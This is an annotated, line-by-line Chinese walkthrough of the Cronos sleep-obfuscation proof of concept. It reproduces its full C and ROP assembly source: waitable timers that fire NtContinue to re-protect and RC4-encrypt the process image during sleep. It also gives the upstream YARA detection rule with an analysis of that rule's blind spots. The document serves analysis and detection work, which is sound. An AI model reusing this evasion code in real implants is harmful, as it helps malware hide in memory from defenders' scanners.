# Cronos 源码逐段注释：可等待定时器 + NtContinue + QuadSleep ROP

本文对照库内原文 `上游原文/Cronos/`（上游 `Idov31/Cronos`，GPL-3.0），按执行顺序拆成片段并补写中文注释。代码块是原文，行号指原文文件行号；每个片段后的“注释”是库内补写。Cronos 的机制背景见本专题 [机制与源码拆解.md](../机制与源码拆解.md) 第 3 节。

## 1. `src/Cronos.c` 第 4–57 行：准备参数、载入函数与加密描述

原文：`上游原文/Cronos/src/Cronos.c:4-57`。

```c
void CronosSleep(int sleepTime) {
	HANDLE hProtectionRWTimer;
	HANDLE hProtectionRWXTimer;
	HANDLE hEncryptionTimer;
	HANDLE hDecryptionTimer;
	HANDLE hDummyThreadTimer;

	LARGE_INTEGER protectionRWDueTime;
	LARGE_INTEGER protectionRWXDueTime;
	LARGE_INTEGER encryptionDueTime;
	LARGE_INTEGER decryptionDueTime;
	LARGE_INTEGER dummyDueTime;

	PVOID rcxGadget;
    PVOID rdxGadget;
    PVOID shadowFixerGadget;

	CONTEXT ctxDummyThread = { 0 };
    CONTEXT ctxProtectionRW = { 0 };
    CONTEXT ctxProtectionRWX = { 0 };
    CONTEXT ctxEncryption = { 0 };
    CONTEXT ctxDecryption = { 0 };

	PVOID NtContinue = NULL;
	tSystemFunction032 SystemFunction032 = NULL;

	PVOID ImageBase = NULL;
	DWORD ImageSize = 0;
	DWORD oldProtect = 0;
	CRYPT_BUFFER Image = { 0 };
	DATA_KEY Key = { 0 };
	CHAR keyBuffer[16] = { 0x31, 0x31, 0x31, 0x31, 0x31, 0x31, 0x31, 0x31, 0x18, 0x18, 0x18, 0x18, 0x18, 0x18, 0x18, 0x18 };

	// Load systemfunction032.
	HMODULE hAdvapi32 = LoadLibraryA("Advapi32.dll");
	HMODULE hNtdll = GetModuleHandleA("Ntdll.dll");

	if (hAdvapi32 == 0 || hNtdll == 0)
		return;

	SystemFunction032 = (tSystemFunction032) GetProcAddress(hAdvapi32, "SystemFunction032");
	NtContinue = GetProcAddress(hNtdll, "NtContinue");

	// Getting the image base.
	ImageBase = GetModuleHandleA(NULL);
	ImageSize = ((PIMAGE_NT_HEADERS)((DWORD_PTR)ImageBase + ((PIMAGE_DOS_HEADER)ImageBase)->e_lfanew))->OptionalHeader.SizeOfImage;

	// Initializing the image and key for SystemFunction032.
	Key.Buffer = keyBuffer;
	Key.Length = Key.MaximumLength = 16;

	Image.Buffer = ImageBase;
	Image.Length = Image.MaximumLength = ImageSize;
```

逐段注释：

- 第 5–9、11–15、21–25 行：四个定时器句柄、五个到期时间、五个 `CONTEXT`。`hDummyThreadTimer` 只用于捕获一份可用的线程上下文，其余四个各负责一次状态切换。所有 `CONTEXT` 都先清零，避免把未定义寄存器值带进后续 `NtContinue`。
- 第 17–19 行：三个 ROP 工具地址，后面由 `findGadget`（见 `src/Utils.c:31-74`）在已加载模块里按字节模式查找。
- 第 33–35 行：`CRYPT_BUFFER` 与 `DATA_KEY` 是同一布局的两个别名（`headers/Cronos.h:16-20`）：`Length`、`MaximumLength`、`Buffer`，与 `USTRING` 相同，供 `SystemFunction032` 使用。`SystemFunction032` 是 Advapi32 未文档化导出的 RC4 入口，输入输出都是“密钥结构 + 数据缓冲区”两个指针。
- 第 35 行：16 字节密钥写死在栈上（8 个 `0x31`、8 个 `0x18`）。每次睡眠用同一把密钥，且密钥就放在当前线程栈上；加密后若栈上这段内容未被清理，分析者可从中还原密钥。
- 第 38–45 行：`LoadLibraryA` 加载 Advapi32 并取 `SystemFunction032`，从 ntdll 取 `NtContinue`。两者都按名字解析，没有解析系统调用号，也没有对导入表做隐藏。
- 第 48–49 行：`ImageBase` 取自 `GetModuleHandleA(NULL)`，`ImageSize` 取 PE 头 `SizeOfImage`，即**整个宿主映像**（含 DOS 头、NT 头、全部节和节间空隙），不是只加密 shellcode 所在的小区域。注入到别的进程时，被加密的就是那个宿主进程的映像。
- 第 52–56 行：`Key` 与 `Image` 两个描述结构分别指向栈上密钥和映像范围；`Length` 与 `MaximumLength` 设成同一个值，表示整段一次处理。

## 2. `src/Cronos.c` 第 58–87 行：创建定时器并借“假”定时器捕获上下文

原文：`上游原文/Cronos/src/Cronos.c:58-87`。

```c
	// Creating the waitable timers.
	hProtectionRWTimer = CreateWaitableTimerW(NULL, TRUE, L"ProtectionRWTimer");
	hProtectionRWXTimer = CreateWaitableTimerW(NULL, TRUE, L"ProtectionRWXTimer");
	hEncryptionTimer = CreateWaitableTimerW(NULL, TRUE, L"EncryptionTimer");
	hDecryptionTimer = CreateWaitableTimerW(NULL, TRUE, L"DecryptionTimer");
	hDummyThreadTimer = CreateWaitableTimerW(NULL, TRUE, L"DummyTimer");

	if (hProtectionRWTimer == 0 || hProtectionRWXTimer == 0 ||
		hEncryptionTimer == 0 || hDecryptionTimer == 0 || hDummyThreadTimer == 0) {

		printf("[ - ] Failed to create waitable timers: %d", GetLastError());
		FreeLibrary(hAdvapi32);
		return;
	}

	InitializeTimerMs(&dummyDueTime, 0);

	// Capture apc context.
	if (!SetWaitableTimer(hDummyThreadTimer, &dummyDueTime, 0, (PTIMERAPCROUTINE) RtlCaptureContext, &ctxDummyThread, FALSE)) {
		printf("[ - ] Failed to capture context: %d", GetLastError());
		goto CleanUp;
	}
	SleepEx(INFINITE, TRUE);

	// Creating the contexts.
	memcpy(&ctxProtectionRW,  &ctxDummyThread, sizeof(CONTEXT));
    memcpy(&ctxEncryption,    &ctxDummyThread, sizeof(CONTEXT));
    memcpy(&ctxDecryption,    &ctxDummyThread, sizeof(CONTEXT));
    memcpy(&ctxProtectionRWX, &ctxDummyThread, sizeof(CONTEXT));
```

逐段注释：

- 第 59–63 行：五个定时器全部是**命名**的可等待定时器（`L"ProtectionRWTimer"` 等），对象名进入会话的 `\Sessions\<n>\BaseNamedObjects` 命名空间。对本进程来说只是方便调试的名字；对检测方来说，这些名字可以按字符串扫描或通过对象枚举发现。`TRUE` 表示手动重置，所以每个定时器只会被触发一次。
- 第 73–76 行：`InitializeTimerMs`（`headers/Cronos.h:9-13`）把“多少秒后到期”换算成 `LARGE_INTEGER`。换算公式先算正数 100ns 单位再取负，按 `SetWaitableTimer` 文档，负值表示相对时间（`上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/synchapi/nf-synchapi-setwaitabletimer.md:78`）。
- 第 76 行：把 `RtlCaptureContext` 本身注册为该定时器的完成例程，`lpArg` 指向栈上的 `ctxDummyThread`。`RtlCaptureContext(ContextRecord)` 的第一个参数就是 `CONTEXT*`，所以定时器到期时系统会把“APC 派发点的寄存器快照”直接写进这块栈内存。这不是为了执行任何逻辑，只是为了拿到一份 `Rsp` 合法、返回地址指向系统代码的线程上下文，供后面所有 `NtContinue` 伪造调用时复用。
- 第 80 行：`SleepEx(INFINITE, TRUE)` 让当前线程进入可警告等待。可等待定时器的完成例程以 APC 形式排入“调用 `SetWaitableTimer` 的那个线程”，只有该线程处于可警告状态才会执行（`上游原文/MicrosoftDocs-win32/desktop-src/Sync/waitable-timer-objects.md:41`、`using-a-waitable-timer-with-an-asynchronous-procedure-call.md:13`）。APC 执行完、队列为空后 `SleepEx` 才返回 `WAIT_IO_COMPLETION`。
- 第 83–86 行：以 `ctxDummyThread` 为模板复制四份上下文。之后每个上下文只改 `Rsp`、`Rip` 和参数寄存器，其余寄存器仍保留捕获时的值；这保证了调用发生时栈指针落在 `SleepEx` 的调用栈附近，而不是随手一个地址。

## 3. `src/Cronos.c` 第 88–126 行：用 `CONTEXT` 伪造四次函数调用，并查找 gadget

原文：`上游原文/Cronos/src/Cronos.c:88-126`。

```c
	// VirtualProtect( ImageBase, ImageSize, PAGE_READWRITE, &OldProtect );
	ctxProtectionRW.Rsp -= (8 + 0x150);
	ctxProtectionRW.Rip = (DWORD_PTR) VirtualProtect;
	ctxProtectionRW.Rcx = (DWORD_PTR) ImageBase;
	ctxProtectionRW.Rdx = ImageSize;
	ctxProtectionRW.R8  = PAGE_READWRITE;
	ctxProtectionRW.R9  = (DWORD_PTR) &oldProtect;

	ctxEncryption.Rsp -= (8 + 0xF0);
	ctxEncryption.Rip = (DWORD_PTR) SystemFunction032;
	ctxEncryption.Rcx = (DWORD_PTR) &Image;
	ctxEncryption.Rdx = (DWORD_PTR) &Key;

    ctxDecryption.Rsp   -= (8 + 0x90);
	ctxDecryption.Rip   = (DWORD_PTR) SystemFunction032;
	ctxDecryption.Rcx   = (DWORD_PTR) &Image;
	ctxDecryption.Rdx   = (DWORD_PTR) &Key;

	ctxProtectionRWX.Rsp -= (8 + 0x30);
	ctxProtectionRWX.Rip = (DWORD_PTR) VirtualProtect;
	ctxProtectionRWX.Rcx = (DWORD_PTR) ImageBase;
	ctxProtectionRWX.Rdx = ImageSize;
	ctxProtectionRWX.R8  = PAGE_EXECUTE_READWRITE;
	ctxProtectionRWX.R9  = (DWORD_PTR) &oldProtect;

    InitializeTimerMs(&protectionRWDueTime,   0 );
    InitializeTimerMs(&encryptionDueTime,     1 );
    InitializeTimerMs(&decryptionDueTime,     sleepTime-1 );
    InitializeTimerMs(&protectionRWXDueTime,  sleepTime);

	// Getting the gadgets for the sleepex rop.
	rcxGadget = findGadget((PBYTE) "\x59\xC3", "xx");
    rdxGadget = findGadget((PBYTE) "\x5A\xC3", "xx");
    shadowFixerGadget = findGadget((PBYTE) "\x48\x83\xC4\x20\x5F\xC3", "xxxxxx");

    if(rcxGadget == 0 || rdxGadget == 0 || shadowFixerGadget == 0) {
        printf("[!] Error finding gadget\n");
        goto CleanUp;
    }
```

逐段注释：

- 第 88–94 行：`ctxProtectionRW` 让线程“调用” `VirtualProtect(ImageBase, ImageSize, PAGE_READWRITE, &oldProtect)`。按 x64 调用约定，前四个参数放在 `Rcx`、`Rdx`、`R8`、`R9`；把 `Rip` 设为函数入口、寄存器设成参数，再由 `NtContinue` 恢复即可完成一次没有 `call` 指令的调用。第 89 行把 `Rsp` 减去 `8 + 0x150`：减 8 是给 `ret` 准备返回地址槽（`ret` 从 `[Rsp]` 弹出目标），`0x150` 让新的 `Rsp` 恰好落在 `QuadSleep` 事先布好的某个 `SleepEx` 帧上。
- 第 96–99 行：加密上下文调用 `SystemFunction032(&Image, &Key)`。注意参数顺序是“数据、密钥”。`Rsp` 偏移 `8 + 0xF0` 对应下一段 `QuadSleep` 栈布局里的第二个返回槽。
- 第 101–104 行：解密上下文与加密完全相同的调用。RC4 对称，同一密钥同一函数再做一次就是还原。偏移 `8 + 0x90` 对应第三个返回槽。
- 第 106–111 行：最后把映像权限设为 `PAGE_EXECUTE_READWRITE`，偏移 `8 + 0x30` 对应第四个返回槽，之后流程回到 `QuadSleep` 的 `end` 标签。**这里与 `README.md` 的描述“change the permissions from RW to RX”不一致：代码恢复的是 RWX，不是 RX。** 任何按“休眠前 RW、唤醒后 RX”写的检测假设，都要以实际实现为准。
- 第 113–116 行：四个到期时间分别是 0 秒、1 秒、`sleepTime - 1` 秒、`sleepTime` 秒。因此完整的休眠窗口取决于调用参数 `sleepTime`；加密在 0 秒改权限后、1 秒时执行，解密在结束前 1 秒执行，最后 0 秒差恢复权限。初始的 0 秒定时器放在后面 `SetWaitableTimer` 调用里一并启动。
- 第 119–121 行：三个 gadget 的字节模式：`59 C3` 是 `pop rcx; ret`，`5A C3` 是 `pop rdx; ret`，`48 83 C4 20 5F C3` 是 `add rsp, 0x20; pop rdi; ret`（跳过 32 字节 shadow space、恢复 `rdi` 后返回）。`findGadget` 从第二个已加载模块开始逐个扫 `.text` 节，找到即返回（`src/Utils.c:54-64`），所以结果依赖当时加载了哪些 DLL 及其版本。
- 第 123–126 行：任一 gadget 找不到就跳到 `CleanUp`，已创建的五个定时器句柄在 `CleanUp` 里关闭（第 141–147 行）。注意这里没有先 `CancelWaitableTimer`，如果失败发生在 `SetWaitableTimer` 之后（本函数里不会），关闭句柄不一定撤回已排队 APC。

## 4. `src/Cronos.c` 第 128–148 行：挂定时器、进入 QuadSleep、清理

原文：`上游原文/Cronos/src/Cronos.c:128-148`。

```c
	// Setting the timers.
	if (!SetWaitableTimer(hDecryptionTimer, &decryptionDueTime, 0, NtContinue, &ctxDecryption, FALSE) ||
		!SetWaitableTimer(hProtectionRWXTimer, &protectionRWXDueTime, 0, NtContinue, &ctxProtectionRWX, FALSE) ||
		!SetWaitableTimer(hProtectionRWTimer, &protectionRWDueTime, 0, NtContinue, &ctxProtectionRW, FALSE) ||
		!SetWaitableTimer(hEncryptionTimer, &encryptionDueTime, 0, NtContinue, &ctxEncryption, FALSE))
	{
		printf("[ - ] Failed to SetWaitableTimer: %d", GetLastError());
		goto CleanUp;
	}

	// Executing the code.
	QuadSleep(rcxGadget, rdxGadget, shadowFixerGadget, (PVOID) SleepEx);

CleanUp:
	CloseHandle(hDummyThreadTimer);
	CloseHandle(hDecryptionTimer);
	CloseHandle(hProtectionRWXTimer);
	CloseHandle(hProtectionRWTimer);
	CloseHandle(hEncryptionTimer);
	FreeLibrary(hAdvapi32);
}
```

逐段注释：

- 第 129–132 行：四个定时器都以 `NtContinue` 作为完成例程，`lpArg` 是各自的 `CONTEXT`。定时器到期时，内核把“调用 `NtContinue(ctx)`”这个 APC 排到调用者线程；`NtContinue` 在 APC 派发点把寄存器整体换成 `ctx` 里的值，于是线程改去执行 `VirtualProtect`、`SystemFunction032` 等函数。`lPeriod` 传 0 表示单次触发。
- 顺序说明：函数参数求值从右往左，左到右的 `||` 短路保证先设解密定时器、再设 RWX、再设 RW、最后设加密，四者到期时间由 `LARGE_INTEGER` 决定，和设置顺序无关。四个定时器的到期时间都相对“现在”计算，因此从调用 `SetWaitableTimer` 到最后一个到期，窗口约等于 `sleepTime` 秒；`QuadSleep` 自身耗时会使实际窗口略长。
- 第 139 行：`QuadSleep(rcxGadget, rdxGadget, shadowFixerGadget, SleepEx)` 进入汇编例程（`src/asm/rop.asm`），当前线程从此停在层层嵌套的可警告等待中，等待四个 APC 依次把自己“接”到 `NtContinue` 的下一次调用上。
- 第 141–147 行：`CloseHandle` 关闭五个定时器对象并释放 Advapi32 引用。函数返回后 `CronosSleep` 的栈帧已失效，但四个 `CONTEXT` 曾被内核以 `NtContinue` 的 APC 参数形式引用；最后一个 APC（恢复 RWX）执行完即不再引用，所以这里的清理发生在全部 APC 派发之后。

## 5. `src/asm/rop.asm` 全文：为四次 `SleepEx` 准备返回地址链

原文：`上游原文/Cronos/src/asm/rop.asm:1-59`。

```asm
[BITS 64]

GLOBAL QuadSleep
EXTERN SleepEx

[SECTION .text]

QuadSleep:
    sub rsp, 0x28               ;0x28
    mov r10, end
    push r10                    ;0x30
    push r9                     ;0x38

    mov r10, 0xFFFFFFFF
    push r10    ;first arg      ;0x40
    push rcx                    ;0x48
    mov r10, 1
    push r10    ;second arg     ;0x50
    push rdx                    ;0x58

    lea r10, [rdx + 1]
    push r10                     ;0x60

    sub rsp, 0x28                ;0x88
    push r8                      ;0x90
    push r9                      ;0x98
    mov r10, 0xFFFFFFFF
    push r10    ;first arg       ;0xA0
    push rcx                     ;0xA8
    mov r10, 1
    push r10    ;second arg      ;0xB0
    push rdx                     ;0xB8

    lea r10, [rdx + 1]
    push r10                     ;0xC0

    sub rsp, 0x28                ;0xE8
    push r8                      ;0xF0
    push r9                      ;0xF8
    mov r10, 0xFFFFFFFF
    push r10    ;first arg       ;0x100
    push rcx                    ;0x108
    mov r10, 1
    push r10    ;second arg      ;0x110
    push rdx                     ;0x118

    lea r10, [rdx + 1]
    push r10                     ;0x120
    
    sub rsp, 0x28                ;0x148
    push r8                      ;0x150
    mov rcx, 0xFFFFFFFF ;first arg
    mov rdx, 1          ;second arg

    jmp r9

end:
    add rsp, 0x28
    ret
```

逐段注释：

- 第 9 行：`sub rsp, 0x28` 预留 32 字节 shadow space 加 8 字节对齐，使 `rsp` 在后续 `jmp SleepEx` 时符合 x64 ABI 对调用点栈对齐的要求。
- 第 10–12 行：把 `end` 标签地址和第四个参数 `r9`（`SleepEx` 地址）压栈。最外层（第一个执行的）`SleepEx` 返回时，`ret` 会弹出某个返回槽；`end` 是最后一个 `SleepEx` 的返回目标，`r9` 则是内层帧里“返回后再跳去下一个 `SleepEx`”的地址。
- 第 14–22 行：为第二层 `SleepEx` 压入参数：`0xFFFFFFFF`（`INFINITE` 超时，低 32 位）、`rcx`、`1`（`TRUE`，可警告）、`rdx`，再压入 `rdx + 1`。这里的参数传递刻意混用“寄存器 `rcx`/`rdx`”和“栈上的返回槽”，因为每层 `SleepEx` 都是通过 `ret` 进入、通过 `ret` 离开，参数需要在 `ret` 之后仍留在正确位置。
- 第 24–35、37–48 行：同样的结构重复两次，各自先 `sub rsp, 0x28` 再压参数，形成第二、第三、第四层帧。三处 `push r8` 保存的是 `shadowFixerGadget`；它在每次从 `VirtualProtect`/`SystemFunction032` 返回、需要跳过被调用者使用的 32 字节 shadow space 时兜住栈平衡。
- 第 50–55 行：最后一层只留 `shadowFixerGadget`，把 `rcx`/`rdx` 设成 `INFINITE`、`TRUE`，`jmp r9` 直接进入第一层 `SleepEx`。没有 `call`，所以第一层 `SleepEx` 的返回地址就是第 51 行压入的 `r8`。
- 第 57–59 行：所有 `SleepEx` 返回后落到 `end`，`add rsp, 0x28; ret` 回到 `CronosSleep` 调用 `QuadSleep` 之后。整段没有 `ret` 到 `SleepEx` 之外的未知地址，正常情况下每一次 `ret` 都有对应的 `push`。

和 `Cronos.c` 的对应关系：`ctxProtectionRW.Rsp`、`ctxEncryption.Rsp`、`ctxDecryption.Rsp`、`ctxProtectionRWX.Rsp` 的偏移 `0x150`、`0xF0`、`0x90`、`0x30` 正是上面注释里标出的四个 `push r8` 位置（`;0x150`、`;0xF0`、`;0x90`、`;0x30`），再加上 `8` 把 `Rsp` 指回刚压入的返回地址槽。`NtContinue` 把线程切到这个 `Rsp` 后，目标函数返回时会弹出该槽里的 `shadowFixerGadget`，由它跳过 shadow space 并 `ret` 到上一层 `SleepEx` 帧，依次把控制权交回 `QuadSleep` 搭好的等待链。

## 6. `Cronos.yara` 全文：上游自带的文件特征

原文：`上游原文/Cronos/Cronos.yara:1-38`（许可证见 `上游原文/Cronos/LICENSE`，GPL-3.0）。

```yara
/*
   Author: Ido Veltzman
   Date: 2022-09-26
   Identifier: Cronos
   Reference: https://github.com/Idov31/Cronos
*/

rule Cronos {
   meta:
      description = "Cronos Sleep Obfuscation"
      author = "Ido Veltzman"
      reference = "https://github.com/Idov31/Cronos"
      date = "2022-09-26"
   strings:
      $s1 = "[ + ] Code executed!" fullword ascii
      $s2 = "[ - ] Failed to create waitable timers: %d" fullword ascii
      $s3 = "[ - ] Failed to SetWaitableTimer: %d" fullword ascii
      $s4 = "[!] Error finding gadget" fullword ascii
      $s5 = "[ - ] Failed to capture context: %d" fullword ascii
      $s6 = "EncryptionTimer" fullword wide
      $s7 = "[ + ] Sleeping" fullword ascii
      $s8 = "SystemFunction032" fullword ascii
      $s9 = "NtContinue" fullword ascii
      $s10 = "DecryptionTimer" fullword wide
      $s11 = "ProtectionRWTimer" fullword wide
      $s12 = "ProtectionRWXTimer" fullword wide
      $s13 = "DummyTimer" fullword wide

      $op0 = { 41 52 41 51 41 ba ff ff ff ff 41 52 51 41 ba 01 }
      $op1 = { b9 ff ff ff ff ff 15 07 5c 01 00 41 b8 d0 04 00 }
      $op2 = { e8 c4 ff ff ff 33 d2 48 8d 4d f0 41 b8 d0 04 00 }
   condition:
      uint16(0) == 0x5a4d and filesize < 400KB and
      ( 8 of them and all of ($op*) )
}
```

逐段注释：

- 第 12–18 行：13 个字符串中，`$s2`、`$s3`、`$s4`、`$s5` 是 `Cronos.c` 里的 `printf` 错误提示文案，`$s1`、`$s7` 来自 `src/Main.c` 的演示输出；它们只出现在 PoC 可执行文件里，把 Cronos 函数静态链接进别的载荷时不会出现。
- 第 19–24 行：`$s6`、`$s10`、`$s11`、`$s12`、`$s13` 是五个命名定时器的 UTF-16 宽字符串；这部分跟实现行为绑定更紧，改名即失效（`CreateWaitableTimerW` 第二个参数改为 `NULL` 就不再留下名字）。`$s8`、`$s9` 是 `LoadLibraryA`/`GetProcAddress` 的参数文本，按名解析改走哈希后也会消失。
- 第 26–28 行：三条操作码片段分别对应 `QuadSleep` 的压栈序列和 `findGadget` 调用点附近代码，用来把规则限定在编译产物而不是任意含字符串的文件；它们依赖具体编译器和优化级别，换编译器后会变。
- 第 30–31 行：条件要求 PE 头、小于 400 KB、13 个字符串中至少命中 8 个且三条操作码片段全中。这是面向**磁盘文件**的窄规则，对加壳、混淆字符串或注入后只存在于内存的副本无效；内存扫描和线程序列检测见 [检测映射.md](../检测映射.md)。

## 7. `src/Utils.c` 中 gadget 查找的要点

原文：`上游原文/Cronos/src/Utils.c:31-74`（`findGadget`）。

- 第 44–50 行：`EnumProcessModules` 取当前进程模块列表，若第一遍缓冲区不够就 `realloc` 再取一次。
- 第 54–64 行：从下标 1（跳过主模块）开始遍历，对每个模块调用 `GetModuleFileNameExA` 取路径，再进 `findInModule` 扫 `.text` 节（第 21–29 行）。找到第一个匹配就 `break`，结果取决于模块加载顺序和系统 DLL 版本。
- 第 65–73 行：任何失败路径都会跳到 `end` 释放 `moduleList`、`moduleName` 并关闭进程伪句柄。`moduleName` 在循环中每次 `malloc`，但只释放最后一个，前几次的指针泄漏（PoC 规模下影响有限，做成常驻组件时需要修正）。
- 该工具依赖 `psapi.h`/`Psapi.lib`（`EnumProcessModules`、`GetModuleFileNameExA`），与 Cronos 其余部分采用 `LoadLibraryA`/`GetProcAddress` 的动态解析风格不一致，是额外的导入表特征。

## 8. 与原文的对应关系和校验

- 原文目录：`上游原文/Cronos/`；逐文件 SHA-256 见 `上游原文/SHA256SUMS.txt`。
- 本文引用行号均按上述固定提交（`474954c90afee6fe7da191fd9a5dc677ef46ccf0`）的原文文件核对。
- 本文的注释为库内补写，代码块未改动；未在本机编译或运行 Cronos。
